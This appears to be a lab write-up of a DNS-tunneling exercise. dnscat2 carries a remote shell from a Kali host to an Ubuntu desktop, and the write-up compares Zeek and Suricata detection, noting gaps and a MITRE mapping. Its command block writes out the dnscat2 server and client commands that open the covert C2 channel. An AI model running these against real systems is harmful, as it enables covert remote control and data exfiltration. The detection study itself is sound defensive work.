# Scenario 07 — Encrypted DNS Tunneling (`dnscat2`)

## Objective

Establish an encrypted DNS tunnel between Ubuntu Desktop and Kali Linux using `dnscat2`, execute a remote shell request, and compare Zeek `dns.log` behavioral indicators against Suricata signature detection.

## Environment

| Role | Hostname / Label | IP Address | Relevant Services / Tools |
|---|---|---|---|
| Attacker / C2 | `kali` | `10.0.2.4` | `dnscat2-server` (UDP `53`) |
| Target | `Ubuntu-Desktop` | `10.0.2.15` | `dnscat` client |
| Monitoring | `Ubuntu-Server` | `10.0.2.3` | Zeek (`dns.log`), Suricata (`eve.json`) |

## Observed Activity

1. **Server startup:** `sudo dnscat2-server` started on Kali (`0.0.0.0:53`) and generated an ephemeral pre-shared secret.
2. **Client connection:** `Ubuntu-Desktop` connected via `sudo ./dnscat --dns server=10.0.2.4,port=53 --secret=<generated_secret>`, establishing a mutually authenticated, encrypted session (`Peer verified with pre-shared secret!`, `Session established!`).
3. **Remote interaction:** Listed active windows (`1 :: command (Ubuntu-Desktop) [encrypted and verified]`) and issued `shell` inside `window -i 1` (`Sent request to execute a shell`).

```bash
# Kali — start packaged dnscat2 server (displays generated pre-shared secret)
sudo dnscat2-server

# Ubuntu Desktop — connect client using the generated pre-shared secret
sudo ./dnscat --dns server=10.0.2.4,port=53 --secret=<generated_secret>

# Ubuntu Server — Zeek DNS volume/pattern check and Suricata alert check
sudo grep '"id_orig_h":"10.0.2.15".*"id_resp_h":"10.0.2.4"' /opt/zeek/logs/current/dns.log | wc -l
sudo grep -a '"event_type":"alert"' /var/log/suricata/eve.json | grep "10.0.2.4.*53\|53.*10.0.2.4"
```

## Available Telemetry

- **Zeek (`/opt/zeek/logs/current/dns.log`):** Captured `140` DNS queries from `10.0.2.15:58370` to `10.0.2.4:53`, rotating across `MX`, `TXT`, and `CNAME` record types (`qtype_name`) with high-entropy hex-encoded subdomains prefixed by the literal IOC `dnscat.` (e.g., `dnscat.7c67011c...`).
- **Suricata (`/var/log/suricata/eve.json`):** Zero DNS tunneling alerts triggered.

## Confirmed Detections

- **None (automated alerting):** Suricata produced zero DNS tunneling alerts, and Zeek `dns.log` required manual query/volume inspection to surface the `140` anomalous queries.

## Investigation Findings

Although `dnscat2` encrypted the tunnel payload using a pre-shared secret, DNS protocol metadata in Zeek `dns.log` immediately revealed the covert channel via query volume (`140` requests), unusual record-type rotation (`MX`, `TXT`, `CNAME`), and high-entropy `dnscat.*` subdomains.

## Detection Gaps

- **Confirmed Suricata Gap:** No signature triggered for `dnscat2` traffic in this configuration.
- Zeek `dns.log` requires downstream threshold/entropy correlation or SIEM rules to generate automated alerts.
- If an attacker customized the subdomain prefix to remove the `dnscat.` string, detection would rely entirely on behavioral metrics (subdomain entropy, label length, `TXT`/`MX`/`CNAME` ratio, and query volume).

## Background Noise

- Suricata `eve.json` output contained unrelated `sid:2022973` (`ET INFO Possible Kali Linux hostname in DHCP Request Packet`) and `sid:2221036` (`SURICATA HTTP Response excessive header repetition`) alerts matching the `grep` filter.

## MITRE ATT&CK Mapping

- [T1048.001 — Exfiltration Over Symmetric Encrypted Non-C2 Protocol](https://attack.mitre.org/techniques/T1048/001/) (Observed: encrypted `dnscat2` DNS channel; Supporting Telemetry: Zeek `dns.log`; Gap: Suricata).
- [T1071.004 — Application Layer Protocol: DNS](https://attack.mitre.org/techniques/T1071/004/) (Observed: remote `shell` over DNS; Supporting Telemetry: Zeek `dns.log` volume & `MX`/`TXT`/`CNAME` rotation).

## Evidence References

1. [dnscat2 server on Kali](../../evidence/screenshots/07-dns-tunneling_01-attack-kali-dnscat2-server.png) — Listening on UDP `53` with generated secret.
2. [dnscat2 client connected](../../evidence/screenshots/07-dns-tunneling_02-attack-desktop-dnscat-client-connected.png) — `Peer verified with pre-shared secret!` and `Session established!`.
3. [dnscat2 session list](../../evidence/screenshots/07-dns-tunneling_03-attack-kali-dnscat2-session-list.png) — Shows `[encrypted and verified]` command session.
4. [dnscat2 shell interaction](../../evidence/screenshots/07-dns-tunneling_04-attack-kali-session-interact.png) — `ENCRYPTED AND VERIFIED!` session issuing `shell`.
5. [Zeek `dns.log` volume and IOCs](../../evidence/screenshots/07-dns-tunneling_05-detection-zeek-dns-log-volume.png) — `140` queries with `MX`/`TXT`/`CNAME` rotation and `dnscat.` prefix.
6. [Suricata DNS tunneling gap](../../evidence/screenshots/07-dns-tunneling_06-suricata-no-dns-tunnel-signature-gap.png) — Only unrelated DHCP/HTTP alerts in `eve.json`.

## Lessons Learned

- Encrypting a covert channel does not hide protocol metadata: DNS query frequency, record-type distribution (`TXT`/`MX`/`CNAME`), and subdomain entropy remain strong behavioral indicators.
